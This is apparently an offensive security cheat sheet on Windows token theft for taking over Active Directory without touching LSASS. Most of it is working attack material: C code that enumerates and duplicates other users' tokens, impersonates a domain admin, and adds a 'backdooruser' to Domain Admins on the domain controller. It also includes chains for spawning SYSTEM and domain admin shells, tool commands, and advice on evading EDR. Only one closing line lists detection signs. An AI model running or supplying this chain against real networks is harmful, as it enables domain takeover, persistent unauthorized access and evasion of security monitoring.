# Windows Token Manipulation: Active Directory Compromise Without LSASS Access

Local admin can enumerate all system-wide token handles via `NtQuerySystemInformation`, duplicate domain admin tokens from kernel memory, and impersonate w/o reading LSASS — bypassing EDR detections focused on LSASS access patterns.

## Indicators

1. Domain admin logged in interactively on server (console/RDP) — primary tokens reside in kernel memory, accessible to local admins w/ `SeDebugPrivilege`
2. `SeDebugPrivilege` available to local admins — enables `OpenProcess(PROCESS_DUP_HANDLE)` on all processes
3. `SeImpersonatePrivilege` present — required for `ImpersonateLoggedOnUser`; granted to local service accounts + local admins by default

---

## Token Types

**Primary tokens** — created on interactive logon (console/RDP). Associated w/ process. Credentials in LSASS for SSO. Duplicable → spawn new processes as logged-in user.

**Impersonation tokens** — created on remote logon (SMB/WinRM). Associated w/ thread. No LSASS credentials. `SecurityImpersonationLevel` values:
- `SecurityAnonymous` — cannot identify
- `SecurityIdentification` — can identify, not impersonate
- `SecurityImpersonate` — impersonate on local system
- `SecurityDelegation` — impersonate local + remote

---

## Exploitation

### 1. Enumerate System-Wide Token Handles

```c
NtQuerySystemInformation(SystemHandleInformation, handleTableInformation, size, &returnLength);

for (DWORD i = 0; i < handleTableInformation->NumberOfHandles; i++) {
    SYSTEM_HANDLE_TABLE_ENTRY_INFO handleInfo = handleTableInformation->Handles[i];
    // PROCESS_DUP_HANDLE requires SeDebugPrivilege for processes not owned by current user
    HANDLE process = OpenProcess(PROCESS_DUP_HANDLE, FALSE, handleInfo.ProcessId);
    DuplicateHandle(process, (HANDLE)handleInfo.HandleValue,
                    GetCurrentProcess(), &dupHandle, 0, FALSE, DUPLICATE_SAME_ACCESS);
    // NtQueryObject: check if dupHandle type is "Token"
    // GetTokenInformation(dupHandle, TokenOwner, ...) → read user SID
    // Compare SID to known domain admin accounts
}
```

### 2. Impersonate via ImpersonateLoggedOnUser

```c
ImpersonateLoggedOnUser(duplicated_token);
// Code here runs as impersonated user
NetUserAdd(L"\\\\dc.target.example.com", 1, (LPBYTE)&userInfo, &paramError);
NetGroupAddUser(L"\\\\dc.target.example.com", L"Domain Admins", newUsername);
RevertToSelf();
```

Note: new processes spawned inside impersonation context do NOT inherit impersonated identity.

### 3. Spawn Process as Another User (CreateProcessAsUserW)

Requires `SeTCBPrivilege` (SYSTEM only) → two-step:

```c
// Step 1: Get SYSTEM token, spawn SYSTEM shell
CreateProcessWithTokenW(system_token, LOGON_WITH_PROFILE,
                        L"C:\\Windows\\System32\\cmd.exe", NULL, ...);

// Step 2: From SYSTEM shell, spawn as domain admin
// CreateProcessAsUserW available to SYSTEM
CreateProcessAsUserW(domain_admin_token, L"C:\\Windows\\System32\\cmd.exe", ...);
```

### 4. Fix Session ID for Interactive Processes

```c
// Requires SeTCBPrivilege (SYSTEM only)
DWORD current_session_id;
ProcessIdToSessionId(GetCurrentProcessId(), &current_session_id);
SetTokenInformation(duplicated_token, TokenSessionId,
                    &current_session_id, sizeof(DWORD));
// Now CreateProcessAsUserW opens visibly in correct session
```

---

## Tooling

```
Impersonate.exe list
# [0] DOMAIN\Administrator (Primary, Session 2) — PID 1234
# [1] NT AUTHORITY\SYSTEM (Impersonation: Delegate) — PID 5678

Impersonate.exe adduser 0 backdooruser P@ssw0rd "Domain Admins" \\dc.target.example.com
Impersonate.exe exec 0 "whoami /all"
```

| Shell type | adduser | exec to SYSTEM | exec as domain user |
|---|---|---|---|
| Local/RDP | Possible | Possible | Possible |
| PsExec | Possible | Already SYSTEM | Possible |
| WMIExec | Possible | Impossible | Impossible |

WMIExec lacks `SeAssignPrimaryTokenPrivilege` → can't use `CreateProcessAsUserW`.

---

## Validation

**CONFIRM:** `Impersonate.exe list` → domain admin primary tokens appear w/ PID from active RDP/console session.

**EXPLOIT:** `ImpersonateLoggedOnUser` + `NetUserAdd` + `NetGroupAddUser` → create new domain admin.

**POC:** `net use \\dc.target.example.com\C$ /user:DOMAIN\backdooruser P@ssw0rd` → confirms AD compromise w/o LSASS interaction.

---

## Key Takeaways

- Primary tokens from interactive logons accessible in kernel memory to local admins — `NtQuerySystemInformation(SystemHandleInformation)` + `DuplicateHandle` = documented API path, no LSASS touch
- `ImpersonateLoggedOnUser` simplest path but can't spawn persistent processes — SYSTEM → `CreateProcessAsUserW` chain required for persistence
- Session ID mismatch → invisible processes — always call `SetTokenInformation(TokenSessionId)` before spawning interactive processes w/ foreign token
- WMIExec shells can't use `CreateProcessAsUserW` — prefer RDP/console or PsExec-style shells for full token manipulation
- Detect: `OpenProcess(PROCESS_DUP_HANDLE)` across all PIDs, `DuplicateHandle` on token objects across process boundaries, rare `SetTokenInformation(TokenSessionId)` calls
